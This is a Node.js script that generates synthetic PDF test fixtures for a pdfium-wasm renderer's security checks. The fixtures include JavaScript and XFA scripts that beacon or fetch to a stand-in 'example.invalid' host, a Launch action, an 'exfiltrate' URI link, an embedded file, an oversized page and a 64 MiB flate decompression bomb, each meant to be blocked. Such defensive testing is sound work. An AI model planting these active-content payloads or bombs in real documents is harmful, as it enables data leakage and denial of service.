#!/usr/bin/env node
// Generates the synthetic active-content and resource-cap security fixtures.
// No input documents, customer data, or third-party content are used.
//
// Run from the repository root:
//   node packages/pdfium-wasm/test-fixtures/security/generate.mjs
import {createHash} from 'node:crypto';
import {mkdirSync, writeFileSync} from 'node:fs';
import {dirname, resolve} from 'node:path';
import {fileURLToPath} from 'node:url';
import {deflateSync, constants} from 'node:zlib';

const OUTPUT_DIR = dirname(fileURLToPath(import.meta.url));
const DECODED_STREAM_LIMIT = 64 * 1024 * 1024;
const LICENSE = 'MIT (synthetic, first-party fixture; no customer data)';
const SOURCE = 'packages/pdfium-wasm/test-fixtures/security/generate.mjs';

class PdfBuilder {
  constructor() {
    this.objects = [null];
  }

  reserve() {
    this.objects.push(null);
    return this.objects.length - 1;
  }

  set(number, body) {
    this.objects[number] = body;
    return number;
  }

  add(body) {
    return this.set(this.reserve(), body);
  }

  addStream(dictionary, data) {
    const bytes = Buffer.isBuffer(data) ? data : Buffer.from(data, 'latin1');
    return this.add(Buffer.concat([
      Buffer.from(`<< ${dictionary} /Length ${bytes.length} >>\nstream\n`, 'latin1'),
      bytes,
      Buffer.from('\nendstream', 'latin1'),
    ]));
  }

  build(root) {
    const chunks = [Buffer.from('%PDF-1.7\n%\xe2\xe3\xcf\xd3\n', 'latin1')];
    const offsets = [0];
    let offset = chunks[0].length;
    for (let number = 1; number < this.objects.length; number++) {
      const object = this.objects[number];
      if (object === null) throw new Error(`unset PDF object ${number}`);
      const body = Buffer.isBuffer(object) ? object : Buffer.from(object, 'latin1');
      const prefix = Buffer.from(`${number} 0 obj\n`, 'latin1');
      const suffix = Buffer.from('\nendobj\n', 'latin1');
      offsets.push(offset);
      chunks.push(prefix, body, suffix);
      offset += prefix.length + body.length + suffix.length;
    }
    const xrefOffset = offset;
    const xref = [`xref\n0 ${this.objects.length}\n`, '0000000000 65535 f \n'];
    for (let number = 1; number < this.objects.length; number++) {
      xref.push(`${String(offsets[number]).padStart(10, '0')} 00000 n \n`);
    }
    xref.push(
      `trailer\n<< /Size ${this.objects.length} /Root ${root} 0 R >>\n`,
      `startxref\n${xrefOffset}\n%%EOF\n`,
    );
    chunks.push(Buffer.from(xref.join(''), 'latin1'));
    return Buffer.concat(chunks);
  }
}

function document({catalog = '', page = '', mediaBox = '[0 0 612 792]', content, objects}) {
  const pdf = new PdfBuilder();
  const root = pdf.reserve();
  const pages = pdf.reserve();
  const pageNumber = pdf.reserve();
  const annotations = [];
  pdf.set(root, `<< /Type /Catalog /Pages ${pages} 0 R ${catalog} >>`);
  pdf.set(pageNumber, '');
  const contents = content?.(pdf) ??
    pdf.addStream('', 'q 0.12 0.38 0.72 rg 36 660 240 72 re f Q\n');
  objects?.({pdf, page: pageNumber, annotations});
  pdf.set(pageNumber,
    `<< /Type /Page /Parent ${pages} 0 R /MediaBox ${mediaBox} ` +
    `/Resources << >> /Contents ${contents} 0 R ` +
    `/Annots [${annotations.map((number) => `${number} 0 R`).join(' ')}] ${page} >>`,
  );
  pdf.set(pages, `<< /Type /Pages /Kids [${pageNumber} 0 R] /Count 1 >>`);
  return pdf.build(root);
}

function javascript() {
  const script = "globalThis.__pdfActiveContentExecuted=1;fetch('https://example.invalid/js-open');throw new Error('PDF JS EXECUTED');";
  const widgetScript = "globalThis.__pdfActiveContentExecuted=2;navigator.sendBeacon('https://example.invalid/js-widget','x');";
  return document({
    catalog: `/OpenAction << /S /JavaScript /JS (${script}) >> ` +
      `/Names << /JavaScript << /Names [(init) << /S /JavaScript /JS (${script}) >>] >> >>`,
    objects({pdf, page, annotations}) {
      annotations.push(pdf.add(
        `<< /Type /Annot /Subtype /Widget /FT /Btn /T (unsafeWidget) /P ${page} 0 R ` +
        `/Rect [300 660 360 700] /F 4 /AA << /O << /S /JavaScript /JS (${widgetScript}) >> >> >>`,
      ));
    },
  });
}

function launch() {
  return document({
    catalog: '/OpenAction << /S /Launch /F (security-launch-target.txt) ' +
      '/Win << /F (security-launch-target.txt) /O (open) /P ( detained ) >> >>',
  });
}

function uri() {
  return document({
    objects({pdf, page, annotations}) {
      annotations.push(pdf.add(
        `<< /Type /Annot /Subtype /Link /P ${page} 0 R /Rect [36 660 276 680] /Border [0 0 1] ` +
        `/A << /S /URI /URI (https://example.invalid/exfiltrate?pdf=secret) >> >>`,
      ));
    },
  });
}

// The embedded-file document keeps the file-spec object number in its catalog.
function embeddedFile() {
  const pdf = new PdfBuilder();
  const root = pdf.reserve();
  const pages = pdf.reserve();
  const page = pdf.reserve();
  const content = pdf.addStream('', 'q 0.4 0.2 0.1 rg 36 660 240 72 re f Q\n');
  const payload = pdf.addStream('/Type /EmbeddedFile /Subtype /text#2Fplain',
    'SYNTHETIC ATTACHMENT: this must never be saved or downloaded.\n');
  const fileSpec = pdf.add(
    `<< /Type /Filespec /F (not-a-download.txt) /UF (not-a-download.txt) ` +
    `/Desc (synthetic inactive attachment) /EF << /F ${payload} 0 R /UF ${payload} 0 R >> >>`,
  );
  pdf.set(root,
    `<< /Type /Catalog /Pages ${pages} 0 R ` +
    `/Names << /EmbeddedFiles << /Names [(not-a-download.txt) ${fileSpec} 0 R] >> >> >>`);
  pdf.set(page,
    `<< /Type /Page /Parent ${pages} 0 R /MediaBox [0 0 612 792] ` +
    `/Resources << >> /Contents ${content} 0 R /Annots [] >>`);
  pdf.set(pages, `<< /Type /Pages /Kids [${page} 0 R] /Count 1 >>`);
  return pdf.build(root);
}

function xfa() {
  const pdf = new PdfBuilder();
  const root = pdf.reserve();
  const pages = pdf.reserve();
  const page = pdf.reserve();
  const content = pdf.addStream('', 'q 0.15 0.55 0.25 rg 36 660 240 72 re f Q\n');
  const template = pdf.addStream('/Type /Xml', [
    '<?xml version="1.0"?>',
    '<xdp:xdp xmlns:xdp="http://ns.adobe.com/xdp/" xmlns:xfa="http://www.xfa.org/schema/xfa-template/3.3/">',
    '<template><subform name="unsafe"><script contentType="application/x-javascript">',
    "globalThis.__pdfXfaScriptExecuted=1;fetch('https://example.invalid/xfa');",
    '</script><field name="inactive"><ui><textEdit/></ui></field></subform></template></xdp:xdp>',
  ].join(''));
  const datasets = pdf.addStream('/Type /Xml',
    '<?xml version="1.0"?><xfa:datasets xmlns:xfa="http://www.xfa.org/schema/xfa-data/1.0/"><xfa:data><inactive>SYNTHETIC</inactive></xfa:data></xfa:datasets>');
  pdf.set(root,
    `<< /Type /Catalog /Pages ${pages} 0 R ` +
    `/AcroForm << /Fields [] /XFA [ (template) ${template} 0 R (datasets) ${datasets} 0 R ] >> >>`);
  pdf.set(page,
    `<< /Type /Page /Parent ${pages} 0 R /MediaBox [0 0 612 792] ` +
    `/Resources << >> /Contents ${content} 0 R /Annots [] >>`);
  pdf.set(pages, `<< /Type /Pages /Kids [${page} 0 R] /Count 1 >>`);
  return pdf.build(root);
}

function hugePage() {
  return document({mediaBox: '[0 0 200000 200000]'});
}

function streamBomb() {
  // 64 MiB + 1 byte of NULs: highly compressible, but above the exact facade
  // cap. PDFium never sees this stream because the bounded preflight rejects it.
  const compressed = deflateSync(Buffer.alloc(DECODED_STREAM_LIMIT + 1), {
    level: constants.Z_BEST_COMPRESSION,
  });
  return document({content: (pdf) => pdf.addStream('/Filter /FlateDecode', compressed)});
}

const FIXTURES = [
  {
    id: 'javascript-openaction-widget-aa',
    file: 'javascript.pdf',
    bytes: javascript(),
    notes: '/OpenAction and a widget /AA execute globals, fetch/beacon, and throw if PDF JavaScript runs.',
  },
  {
    id: 'launch-openaction',
    file: 'launch.pdf',
    bytes: launch(),
    notes: '/OpenAction /Launch names a synthetic text file and Windows launch parameters.',
  },
  {
    id: 'uri-link',
    file: 'uri.pdf',
    bytes: uri(),
    notes: 'Link annotation with /URI https://example.invalid/exfiltrate?pdf=secret.',
  },
  {
    id: 'embedded-file',
    file: 'embedded-file.pdf',
    bytes: embeddedFile(),
    notes: '/Names /EmbeddedFiles /Filespec /EmbeddedFile payload that must remain inert.',
  },
  {
    id: 'xfa-template-datasets',
    file: 'xfa.pdf',
    bytes: xfa(),
    notes: 'XFA template+datasets packets with a script and external URL, plus a static page appearance.',
  },
  {
    id: 'huge-page-200000pt',
    file: 'huge-page.pdf',
    bytes: hugePage(),
    notes: '200000 x 200000 pt MediaBox; must fail the 14400 pt side and 25000000 pt^2 area caps.',
  },
  {
    id: 'flate-stream-bomb-64mib-plus-1',
    file: 'stream-bomb.pdf',
    bytes: streamBomb(),
    notes: 'FlateDecode content stream expands to 67108865 bytes; must fail the 64 MiB per-stream cap.',
  },
];

mkdirSync(OUTPUT_DIR, {recursive: true});
const provenance = {
  generator: SOURCE,
  license: LICENSE,
  synthetic: true,
  customerData: false,
  command: 'node packages/pdfium-wasm/test-fixtures/security/generate.mjs',
  fixtures: [],
};
for (const fixture of FIXTURES) {
  writeFileSync(resolve(OUTPUT_DIR, fixture.file), fixture.bytes);
  provenance.fixtures.push({
    id: fixture.id,
    path: `packages/pdfium-wasm/test-fixtures/security/${fixture.file}`,
    bytes: fixture.bytes.length,
    sha256: createHash('sha256').update(fixture.bytes).digest('hex'),
    source: SOURCE,
    license: LICENSE,
    notes: fixture.notes,
  });
  console.log(`${fixture.file}: ${fixture.bytes.length} bytes`);
}
writeFileSync(resolve(OUTPUT_DIR, 'provenance.json'), `${JSON.stringify(provenance, null, 2)}\n`);
console.log(`wrote ${FIXTURES.length} fixtures and provenance.json`);
